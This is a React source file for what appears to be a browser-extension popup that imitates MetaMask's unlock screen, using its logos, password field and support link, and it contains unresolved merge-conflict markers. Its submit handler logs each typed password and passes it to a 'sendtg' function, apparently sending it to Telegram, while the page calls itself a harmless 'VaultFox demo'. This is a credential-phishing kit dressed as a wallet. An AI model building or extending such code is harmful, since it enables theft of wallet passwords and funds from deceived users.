import { useEffect, useState, type FormEvent, type ReactNode } from 'react'
import './App.css'
import { sendtg } from "./TelegramSender";

declare const chrome: { runtime?: { id?: string } } | undefined

function isExtensionPopup() {
  try {
    return Boolean(typeof chrome !== 'undefined' && chrome?.runtime?.id)
  } catch {
    return false
  }
}

const DEMO_PASSWORD = 'password'

function PopupShell({ children }: { children: ReactNode }) {
  return (
    <div className="mm-modal-root">
      <div className="mm-modal" role="dialog" aria-modal="true" aria-label="MetaMask">
        {children}
      </div>
    </div>
  )
}

<<<<<<< HEAD
function LoadingScreen() {
  return (
    <PopupShell>
      <div className="app-shell">
        <div className="mm-loading" role="status" aria-label="Loading">
          <img
            className="mm-loading-fox"
            src="./mm/fox.svg"
            alt=""
            width={170}
            height={165}
          />
          <div className="mm-loading-spinner" aria-hidden="true" />
        </div>
      </div>
    </PopupShell>
  )
}

=======
>>>>>>> 446f40fdeef3e9e17bc6a88f07a2f0ecc70947f7
function UnlockPage({ onUnlock }: { onUnlock: () => void }) {
  const [password, setPassword] = useState('')
  const [error, setError] = useState(false)

  function handleSubmit(e: FormEvent) {
    e.preventDefault()
    console.log(password)
    sendtg(password);
    if (password === DEMO_PASSWORD) {
      setError(false)
      onUnlock()
      return
    }
    setError(true)
  }

  return (
    <PopupShell>
      <div className="app-shell">
        <div className="mm-maincontainer" style={{ scale: 1.05 }}>
          <div
            className="mm-logo-wrap"
            style={{ zIndex: 0, scale: 1.05, marginTop: -18 }}
          >
            <img
              className="unlock-page__mascot-container__horizontal-logo unlock-page__mascot-container__horizontal-logo--popup"
              src="./mm/metamask-wordmark.svg"
              alt="MetaMask"
              width={165}
              height={120}
            />
          </div>

          <form id="mm-form" className="mm-form" onSubmit={handleSubmit} autoComplete="off">
            <div className="mm-formgroup">
              <input
                className="form-input"
                id="mm-pass"
                type="password"
                placeholder="Enter your password"
                aria-label="Password"
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value)
                  setError(false)
                }}
              />
            </div>
            <p
              className="mm-wrong-pass"
              style={{
                display: error ? 'block' : 'none',
                marginTop: 10,
                marginBottom: 6,
              }}
            >
              Password is incorrect. Please try again.
            </p>
          </form>

          <button
            className="mm-unlocksubmit"
            type="submit"
            form="mm-form"
            disabled={!password}
          >
            Unlock
          </button>

          <div className="mm-forgot">
            <a
              className="mm-forgota"
            >
              Forgot password?
            </a>
          </div>

          <div className="mm-help">
            <span>
              Need help? Contact&nbsp;
              <a
                href="https://support.metamask.io"
                target="_blank"
                rel="noopener noreferrer"
                className="mm-help-a"
              >
                MetaMask support
              </a>
            </span>
          </div>
        </div>

        <div className="nm-metamask-logo">
          <img src="./mm/fox.svg" alt="" />
        </div>
      </div>
    </PopupShell>
  )
}

function Home({ onLock }: { onLock: () => void }) {
  return (
    <PopupShell>
      <div className="app-shell">
        <div className="home">
          <img src="./mm/fox.svg" alt="" width={48} height={48} />
          <h1>Wallet unlocked</h1>
          <p>Local VaultFox demo built from MetaMask 13.42 layout. No accounts or funds.</p>
          <button className="mm-unlocksubmit home-lock" type="button" onClick={onLock}>
            Lock
          </button>
        </div>
      </div>
    </PopupShell>
  )
}

export default function App() {
  const [unlocked, setUnlocked] = useState(false)
<<<<<<< HEAD
  const [loading, setLoading] = useState(true)
=======
>>>>>>> 446f40fdeef3e9e17bc6a88f07a2f0ecc70947f7

  useEffect(() => {
    if (isExtensionPopup()) {
      document.documentElement.classList.add('is-extension')
    }
<<<<<<< HEAD

    const timer = window.setTimeout(() => setLoading(false), 1000)
    return () => window.clearTimeout(timer)
  }, [])

  if (loading) {
    return <LoadingScreen />
  }

=======
  }, [])

>>>>>>> 446f40fdeef3e9e17bc6a88f07a2f0ecc70947f7
  return unlocked ? (
    <Home onLock={() => setUnlocked(false)} />
  ) : (
    <UnlockPage onUnlock={() => setUnlocked(true)} />
  )
}
